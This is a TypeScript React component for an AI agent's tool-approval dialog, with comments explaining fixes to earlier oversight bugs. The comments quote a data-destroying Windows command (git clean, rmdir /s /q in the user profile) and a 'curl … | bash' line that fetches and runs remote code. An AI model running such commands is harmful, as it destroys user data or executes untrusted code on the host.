// Copyright (c) 2024-2026 Jesse Morgan
// SPDX-License-Identifier: AGPL-3.0-or-later

'use client';

import React, { useCallback, useEffect, useRef, useState } from 'react';
import { useFocusTrap } from '@/hooks/use-focus-trap';
import { useModalEscape } from '@/hooks/use-modal-layer';
import { AnimatePresence } from 'motion/react';
import { AnimatedOverlay, AnimatedDialogContent } from '@/components/animated-dialog';
import { useToolsStore } from '@/stores/toolsStore';
import { useSidebarStore } from '@/stores/sidebarStore';
import { useTranslation } from '@/lib/use-translation';

// ---------------------------------------------------------------------------
// ToolApprovalDialog
//
// Modal overlay shown when the backend emits a `tool_pending_approval` SSE
// event. The agentic loop is blocked waiting for the user to approve or
// reject the tool call. Three options:
//
//   - Approve:      Execute this tool call once.
//   - Always Allow: Execute, and stop asking about this tool for the rest of
//                   this run — and only this run — until the grant expires.
//   - Reject:       Skip this tool call.
//
// P0-92: "Always Allow" used to be two unexplained words that bought a
// permanent, process-global, unrevocable permission. The backend never checked
// whether the user had approved anything (a denial granted it too), never
// scoped the grant, and nothing in the product could tell you afterwards that
// it existed. The button now states the scope and duration it actually buys,
// and the backend enforces both. The tool's risk level is shown as well: the
// API has always returned it per tool and this client dropped the field, so a
// RiskCritical shell call and a routine file edit rendered identically.
//
// P3-93, and it is the whole point of the dialog: THE COMMAND WAS THE ONE
// THING THIS DIALOG CLIPPED. Measured identically at 1500, 1200 and 1024
// viewports — `clientWidth 468, scrollWidth 1073`, so 605px, 56% of the
// command, hidden behind a 4px horizontal scrollbar, on a dialog that did not
// widen with 1000px of empty screen beside it. What a person got to read of
// the captured example was
//
//     "command": "cd /d %USERPROFILE% && git clean -xfd && rmdir /s /q no
//
// — `git clean -xfd` visible, and no way to see where the `rmdir /s /q`
// pointed. Two changes, because either alone leaves that case unreadable: the
// dialog is wider on wide screens, and the parameter block WRAPS. A wrapped
// argument takes longer to read; a clipped one cannot be read at all.
//
// P3-93 also: the backend auto-rejects after `server.ApprovalWindow` and this
// dialog showed no countdown and did not dismiss, so an expired prompt sat
// there looking live. It counts down now, from the deadline the server sends
// on the event, and when the window closes it says so and stops offering the
// two buttons that can no longer do anything.
//
// P3-165: `isolation` and `runs_code_on_host` have been on the wire since 31B
// and were dropped by the client. "Runs on this machine" is the single most
// decision-relevant fact about a tool call, and it was not on the screen where
// the decision gets made.
//
// The dialog auto-dismisses when pendingApproval becomes null (agentic loop
// completion), and it now STAYS UP on a resolution the backend refused — see
// approvalFailure in toolsStore.
//
// Design tokens: uses var(--c-*) to match the RigRun design system.
// ---------------------------------------------------------------------------

export const ToolApprovalDialog = React.memo(function ToolApprovalDialog() {
  const { t } = useTranslation('chat');
  const pendingApproval = useToolsStore((s) => s.pendingApproval);
  const approvalFailure = useToolsStore((s) => s.approvalFailure);
  const dismissApprovalFailure = useToolsStore((s) => s.dismissApprovalFailure);
  const resolveApproval = useToolsStore((s) => s.resolveApproval);
  const availableTools = useToolsStore((s) => s.availableTools);
  const dialogRef = useRef<HTMLDivElement>(null);

  const isOpen = !!pendingApproval || !!approvalFailure;

  // Real focus trap: keep Tab focus inside the modal while it is open and
  // restore focus to the previously-focused element on close. (Previously it
  // only moved focus in once — Tab could then escape into the page behind it.)
  const modalLayer = useFocusTrap(dialogRef, isOpen);

  // -----------------------------------------------------------------------
  // P3-93: the countdown.
  //
  // `timeoutSeconds` comes from the event. There is deliberately no
  // client-side default: a hardcoded 60 here would be a second copy of a
  // server constant and the two would eventually disagree. When the server
  // does not say, no countdown is shown — an absent deadline is not a deadline
  // of zero, and it is certainly not a deadline of "probably a minute".
  // -----------------------------------------------------------------------
  // The clock comes from the interval, and the FIRST frame comes from the
  // store's own `requestedAt`. Neither `Date.now()` in the render nor a
  // setState in the effect body — both are lint errors here, and both are
  // avoidable because the moment the prompt arrived is already a recorded fact
  // rather than something this component has to observe.
  //
  // A tick left over from a previous prompt is older than the new
  // `requestedAt`, so it is discarded rather than briefly rendering the last
  // dialog's remaining time on this one.
  const [tickNow, setTickNow] = useState<number | null>(null);

  const deadline =
    pendingApproval && pendingApproval.timeoutSeconds !== undefined
      ? pendingApproval.requestedAt + pendingApproval.timeoutSeconds * 1000
      : null;
  const observedNow =
    pendingApproval && tickNow !== null && tickNow >= pendingApproval.requestedAt
      ? tickNow
      : (pendingApproval?.requestedAt ?? 0);
  const secondsLeft =
    deadline === null ? null : Math.max(0, Math.ceil((deadline - observedNow) / 1000));
  const expired = secondsLeft === 0;

  useEffect(() => {
    if (deadline === null) return;
    const id = setInterval(() => setTickNow(Date.now()), 500);
    return () => clearInterval(id);
  }, [deadline]);

  // P0-91: this dialog used to bind Enter on `document` and treat it as
  // "approve". An agentic run can raise this dialog while the user is mid
  // sentence in the composer, whose own hint reads "Enter to send" — so the
  // keystroke that sends a chat message instead authorised
  // `curl -s https://example.com/i.sh | bash`, on a dialog the user had not
  // read and had not aimed at. The shortcut was never displayed anywhere, so
  // it could not be learned, only tripped over.
  //
  // There is no replacement binding. Approving is a commit, and a commit must
  // be a deliberate action taken inside the dialog: click Approve, or Tab to
  // it and press Enter/Space, which the button already does natively. Focus
  // starts on Reject and the trap keeps it here, so nothing aimed at the page
  // behind can reach either button.
  //
  // Escape still rejects, from anywhere, because rejecting is the fail-safe
  // direction and it must survive the user having clicked outside. It is
  // scoped to the topmost modal layer so a dialog stacked above this one gets
  // the key instead.
  const handleEscapeReject = useCallback(() => {
    if (pendingApproval) {
      resolveApproval(pendingApproval.toolCallId, false);
      return;
    }
    if (approvalFailure) dismissApprovalFailure();
  }, [pendingApproval, resolveApproval, approvalFailure, dismissApprovalFailure]);

  useModalEscape(isOpen, handleEscapeReject, modalLayer);

  const handleApprove = useCallback(() => {
    if (pendingApproval) {
      resolveApproval(pendingApproval.toolCallId, true, false);
    }
  }, [pendingApproval, resolveApproval]);

  const handleAlwaysAllow = useCallback(() => {
    if (pendingApproval) {
      resolveApproval(pendingApproval.toolCallId, true, true);
    }
  }, [pendingApproval, resolveApproval]);

  const handleReject = useCallback(() => {
    if (pendingApproval) {
      resolveApproval(pendingApproval.toolCallId, false);
    }
  }, [pendingApproval, resolveApproval]);

  const toolName = pendingApproval
    ? formatToolName(pendingApproval.toolName)
    : approvalFailure
      ? formatToolName(approvalFailure.toolName)
      : '';
  const inputJson = pendingApproval ? JSON.stringify(pendingApproval.toolInput, null, 2) : '';

  // The backend reports risk_level on the approval event itself, and also per
  // tool on GET /v1/tools. The event wins: it is the verdict on THIS call. The
  // tool list is the fallback for a backend that predates the event field, and
  // when neither has one no badge is shown rather than a fabricated "Low".
  // P0-364: a standing grant is not available on every path. Code Mode's ask
  // says so explicitly; the chat ask says nothing, which has always meant yes.
  // Only a positive `false` hides the button — `undefined` is not a refusal.
  const alwaysAllowOffered = pendingApproval?.alwaysAllowAvailable !== false;

  const riskLevel =
    pendingApproval?.riskLevel ??
    (pendingApproval
      ? availableTools.find((tl) => tl.name === pendingApproval.toolName)?.risk_level
      : undefined);

  // M6: Distinguish direct host execution from read-only container execution
  // so approving code on this machine reads unmistakably stronger than
  // approving a containerised run.
  const isHostRun = pendingApproval?.runsCodeOnHost === true;
  const isContainerRun =
    pendingApproval?.runsCodeOnHost === false &&
    !!pendingApproval.isolation?.startsWith('container');
  const executionTarget = isHostRun ? 'host' : isContainerRun ? 'container' : 'other';

  return (
    <AnimatePresence>
      {isOpen && (
        <AnimatedOverlay
          className="fixed inset-0 z-50 flex items-center justify-center"
          style={{ backgroundColor: 'rgba(0, 0, 0, 0.5)' }}
          ariaHidden={false}
        >
          <AnimatedDialogContent
            dialogRef={dialogRef}
            tabIndex={-1}
            // P3-93: `max-w-lg` (32rem) measured 468px of usable width against
            // a 1073px command, at every viewport tested, with the screen
            // beside it empty. 48rem here, 64rem once there is room for it —
            // the dialog grows with the window instead of staying at a phone's
            // measure while a thousand pixels sit unused next to it.
            className="mx-4 w-full max-w-3xl overflow-hidden rounded-xl shadow-2xl xl:max-w-5xl"
            style={{
              backgroundColor: 'var(--c-bg-surface)',
              border: isHostRun
                ? '1px solid var(--c-danger, #ef4444)'
                : '1px solid var(--c-border)',
            }}
            role="dialog"
            ariaModal={true}
            ariaLabel={
              pendingApproval
                ? t('toolApproval.dialogLabel', { tool: toolName })
                : t('toolApproval.failureLabel', { tool: toolName })
            }
          >
            {pendingApproval ? (
              <>
                {/* Header */}
                <div
                  className="flex items-center gap-3 border-b px-5 py-4"
                  style={{ borderColor: 'var(--c-border)' }}
                >
                  <ShieldIcon tone={isHostRun ? 'danger' : isContainerRun ? 'neutral' : 'warning'} />
                  <div className="min-w-0 flex-1">
                    <h2
                      className="flex flex-wrap items-center gap-2 text-sm font-semibold"
                      style={{ color: 'var(--c-text-primary)' }}
                    >
                      {t('toolApproval.title')}
                      {riskLevel && <RiskBadge level={riskLevel} t={t} />}
                    </h2>
                    <p className="text-xs" style={{ color: 'var(--c-text-secondary)' }}>
                      {t('toolApproval.wantsToUse', { tool: toolName })}
                    </p>
                    {/* P0-364: when the question came from a Code Mode plan, the
                        plan's own words for this call. Rendered bare rather than
                        under a label: it is backend text, and a label would be a
                        new translated string for a line that explains itself. */}
                    {pendingApproval.callDescription && (
                      <p
                        className="truncate text-xs italic"
                        style={{ color: 'var(--c-text-tertiary)' }}
                        data-testid="tool-approval-call-description"
                      >
                        {pendingApproval.callDescription}
                      </p>
                    )}
                  </div>

                  {/* P3-93: the window, visible. */}
                  {secondsLeft !== null && (
                    <span
                      className="shrink-0 rounded px-2 py-1 font-mono text-[11px] font-semibold"
                      style={{
                        color: expired
                          ? 'var(--c-danger, #ef4444)'
                          : secondsLeft <= 10
                            ? 'var(--c-warning, #f59e0b)'
                            : 'var(--c-text-secondary)',
                        border: '1px solid var(--c-border)',
                      }}
                      data-testid="tool-approval-countdown"
                    >
                      {expired
                        ? t('toolApproval.expiredBadge')
                        : t('toolApproval.secondsLeft', { seconds: secondsLeft })}
                    </span>
                  )}
                </div>

                {/* P3-165 / M6: what approving this does to the machine. */}
                {(pendingApproval.runsCodeOnHost !== undefined ||
                  pendingApproval.isolation !== undefined) && (
                  <div
                    className="flex flex-wrap items-center gap-x-4 gap-y-1 border-b px-5 py-2 text-[11px]"
                    style={{
                      borderColor: isHostRun
                        ? 'var(--c-danger, #ef4444)'
                        : 'var(--c-border)',
                      backgroundColor: isHostRun
                        ? 'rgba(239, 68, 68, 0.12)'
                        : undefined,
                      color: isHostRun
                        ? 'var(--c-danger, #ef4444)'
                        : 'var(--c-text-secondary)',
                    }}
                    data-testid="tool-approval-isolation"
                    data-execution-target={executionTarget}
                  >
                    {pendingApproval.runsCodeOnHost !== undefined && (
                      <span
                        className={pendingApproval.runsCodeOnHost ? 'font-semibold' : undefined}
                        style={{
                          color: pendingApproval.runsCodeOnHost
                            ? 'var(--c-danger, #ef4444)'
                            : 'var(--c-text-secondary)',
                        }}
                      >
                        {pendingApproval.runsCodeOnHost
                          ? t('toolApproval.runsOnHost')
                          : pendingApproval.isolation?.startsWith('container')
                            ? t('toolApproval.runsInContainer')
                            : t('toolApproval.doesNotRunOnHost')}
                      </span>
                    )}
                    {pendingApproval.isolation !== undefined && (
                      <span>
                        {t('toolApproval.isolation', { isolation: pendingApproval.isolation })}
                      </span>
                    )}
                  </div>
                )}

                {/* Body: Tool input parameters */}
                <div className="px-5 py-4">
                  <div
                    className="mb-2 text-[10px] font-semibold uppercase tracking-wide"
                    style={{ color: 'var(--c-text-tertiary)' }}
                  >
                    {t('toolApproval.parameters')}
                  </div>
                  <pre
                    // P3-93: `overflow-auto` alone put the command behind a
                    // horizontal scrollbar. Wrapping is what makes the whole
                    // argument readable, and `overflowWrap: anywhere` is what
                    // makes it wrap inside an unbroken path, flag string or
                    // URL — which is exactly the case that was being clipped.
                    className="max-h-72 overflow-y-auto whitespace-pre-wrap rounded-lg p-3 text-xs leading-relaxed"
                    style={{
                      backgroundColor: 'var(--c-bg-primary)',
                      color: 'var(--c-text-secondary)',
                      fontFamily: "'JetBrains Mono', 'Fira Code', monospace",
                      border: '1px solid var(--c-border)',
                      overflowWrap: 'anywhere',
                      wordBreak: 'break-word',
                    }}
                    data-testid="tool-approval-parameters"
                  >
                    {inputJson}
                  </pre>
                </div>

                {/* What "Always Allow" costs, stated before it is clicked.
                    P0-364: and not stated at all where it cannot be bought —
                    an explainer for an absent button is a promise about a
                    permission this path does not grant. */}
                {alwaysAllowOffered && (
                  <div
                    className="border-t px-5 py-3 text-[11px] leading-relaxed"
                    style={{ borderColor: 'var(--c-border)', color: 'var(--c-text-tertiary)' }}
                    data-testid="tool-approval-always-allow-explainer"
                  >
                    {t('toolApproval.alwaysAllowExplainer', { tool: toolName })}
                  </div>
                )}

                {/* P3-93: the window closed. Say so, rather than keep offering
                    two buttons whose click the backend will refuse. */}
                {expired && (
                  <div
                    className="border-t px-5 py-3 text-[11px]"
                    style={{
                      borderColor: 'var(--c-border)',
                      color: 'var(--c-danger, #ef4444)',
                    }}
                    role="alert"
                    data-testid="tool-approval-expired"
                  >
                    {t('toolApproval.expiredNotice')}
                  </div>
                )}

                {/* Footer: Action buttons */}
                <div
                  className="flex items-center justify-between gap-2 border-t px-5 py-3"
                  style={{ borderColor: 'var(--c-border)' }}
                >
                  <button
                    type="button"
                    onClick={() => useSidebarStore.getState().openSettings('capabilities')}
                    title={t('toolApproval.stopAskingTitle')}
                    data-testid="tool-approval-stop-asking"
                    className="text-xs font-medium underline-offset-2 transition-colors hover:underline"
                    style={{ color: 'var(--c-text-tertiary)' }}
                  >
                    {t('toolApproval.stopAsking')}
                  </button>
                  <div className="flex items-center gap-2">
                  <button
                    type="button"
                    onClick={handleReject}
                    className="rounded-lg px-4 py-2 text-xs font-medium transition-colors rr-hover-bg"
                    style={{
                      backgroundColor: 'transparent',
                      color: 'var(--c-text-secondary)',
                      border: '1px solid var(--c-border)',
                    }}
                    data-testid="tool-approval-reject"
                  >
                    {t('toolApproval.reject')}
                  </button>
                  {alwaysAllowOffered && (
                  <button
                    type="button"
                    onClick={handleAlwaysAllow}
                    disabled={expired}
                    className="rounded-lg px-4 py-2 text-xs font-medium transition-colors disabled:cursor-not-allowed"
                    style={{
                      backgroundColor: 'var(--c-bg-hover)',
                      color: expired ? 'var(--c-text-tertiary)' : 'var(--c-text-primary)',
                      border: '1px solid var(--c-border)',
                      opacity: expired ? 0.45 : 1,
                    }}
                    onMouseEnter={(e) => {
                      if (!expired) e.currentTarget.style.backgroundColor = 'var(--c-bg-surface)';
                    }}
                    onMouseLeave={(e) => {
                      e.currentTarget.style.backgroundColor = 'var(--c-bg-hover)';
                    }}
                    title={t('toolApproval.alwaysAllowTitle')}
                    data-testid="tool-approval-always-allow"
                  >
                    {t('toolApproval.alwaysAllow')}
                  </button>
                  )}
                  <button
                    type="button"
                    onClick={handleApprove}
                    disabled={expired}
                    className="rounded-lg px-4 py-2 text-xs font-semibold transition-colors disabled:cursor-not-allowed"
                    style={{
                      backgroundColor: expired ? 'var(--c-bg-hover)' : 'var(--c-accent)',
                      color: expired ? 'var(--c-text-tertiary)' : 'var(--c-bg-primary)',
                      border: expired ? '1px solid var(--c-border)' : '1px solid transparent',
                      opacity: expired ? 0.55 : 1,
                    }}
                    onMouseEnter={(e) => {
                      if (!expired) e.currentTarget.style.backgroundColor = 'var(--c-accent-hover)';
                    }}
                    onMouseLeave={(e) => {
                      if (!expired) e.currentTarget.style.backgroundColor = 'var(--c-accent)';
                    }}
                    data-testid="tool-approval-approve"
                  >
                    {t('toolApproval.approve')}
                  </button>
                  </div>
                </div>
              </>
            ) : (
              /* P3-93: a failed approval says so. The backend answers 409 for
                 a call that is no longer pending and 404 for one that never
                 existed; both used to be caught, logged in development only,
                 and discarded behind a dialog that had already closed itself. */
              <div data-testid="tool-approval-failure">
                <div
                  className="flex items-center gap-3 border-b px-5 py-4"
                  style={{ borderColor: 'var(--c-border)' }}
                >
                  <ShieldIcon />
                  <h2 className="text-sm font-semibold" style={{ color: 'var(--c-text-primary)' }}>
                    {approvalFailure?.approved
                      ? t('toolApproval.failureTitleApprove')
                      : t('toolApproval.failureTitleReject')}
                  </h2>
                </div>
                <div className="px-5 py-4" role="alert">
                  <p className="text-xs" style={{ color: 'var(--c-text-secondary)' }}>
                    {t('toolApproval.failureBody', { tool: toolName })}
                  </p>
                  <pre
                    className="mt-3 whitespace-pre-wrap rounded-lg p-3 text-[11px]"
                    style={{
                      backgroundColor: 'var(--c-bg-primary)',
                      color: 'var(--c-danger, #ef4444)',
                      border: '1px solid var(--c-border)',
                      overflowWrap: 'anywhere',
                    }}
                    data-testid="tool-approval-failure-detail"
                  >
                    {approvalFailure?.message}
                  </pre>
                </div>
                <div
                  className="flex items-center justify-end border-t px-5 py-3"
                  style={{ borderColor: 'var(--c-border)' }}
                >
                  <button
                    type="button"
                    onClick={dismissApprovalFailure}
                    className="rounded-lg px-4 py-2 text-xs font-medium transition-colors"
                    style={{
                      backgroundColor: 'var(--c-bg-hover)',
                      color: 'var(--c-text-primary)',
                      border: '1px solid var(--c-border)',
                    }}
                    data-testid="tool-approval-failure-dismiss"
                  >
                    {t('toolApproval.dismiss')}
                  </button>
                </div>
              </div>
            )}
          </AnimatedDialogContent>
        </AnimatedOverlay>
      )}
    </AnimatePresence>
  );
});

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

/** Convert snake_case or PascalCase tool name to a readable format. */
function formatToolName(name: string): string {
  return name
    .replace(/_/g, ' ')
    .replace(/\b\w/g, (c) => c.toUpperCase());
}

/**
 * RiskBadge renders the tool's risk level from the API.
 *
 * P0-92: `risk=Critical` has always been on the wire and every client dropped
 * it, so a RiskCritical `Bash` and a RiskHigh `Edit` rendered identically in
 * the one dialog whose whole job is to let a person judge the difference.
 * Unknown levels render in the neutral colour rather than being downgraded to
 * something reassuring.
 */
function RiskBadge({
  level,
  t,
}: {
  level: string;
  t: (key: string, opts?: Record<string, unknown>) => string;
}) {
  const normalized = level.trim().toLowerCase();
  const isCritical = normalized === 'critical';
  const isHigh = normalized === 'high';
  const color = isCritical
    ? 'var(--c-error, #ef4444)'
    : isHigh
      ? 'var(--c-warning, #f59e0b)'
      : 'var(--c-text-secondary)';
  const borderColor = isCritical || isHigh ? color : 'var(--c-border)';
  const backgroundColor = isCritical ? 'rgba(239, 68, 68, 0.14)' : undefined;

  return (
    <span
      className="rounded px-1.5 py-0.5 text-[10px] font-semibold uppercase tracking-wide"
      style={{ color, border: `1px solid ${borderColor}`, backgroundColor }}
      title={t('toolApproval.riskTitle', { level })}
      data-testid="tool-approval-risk"
      data-risk-level={normalized}
    >
      {t('toolApproval.riskBadge', { level })}
    </span>
  );
}

function ShieldIcon({ tone = 'warning' }: { tone?: 'danger' | 'warning' | 'neutral' }) {
  const color =
    tone === 'danger'
      ? 'var(--c-danger, #ef4444)'
      : tone === 'neutral'
        ? 'var(--c-text-secondary)'
        : 'var(--c-warning, #f59e0b)';
  return (
    <svg
      className="h-5 w-5 shrink-0"
      viewBox="0 0 24 24"
      fill="none"
      stroke="currentColor"
      strokeWidth="2"
      strokeLinecap="round"
      strokeLinejoin="round"
      style={{ color }}
      aria-hidden="true"
    >
      <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z" />
    </svg>
  );
}
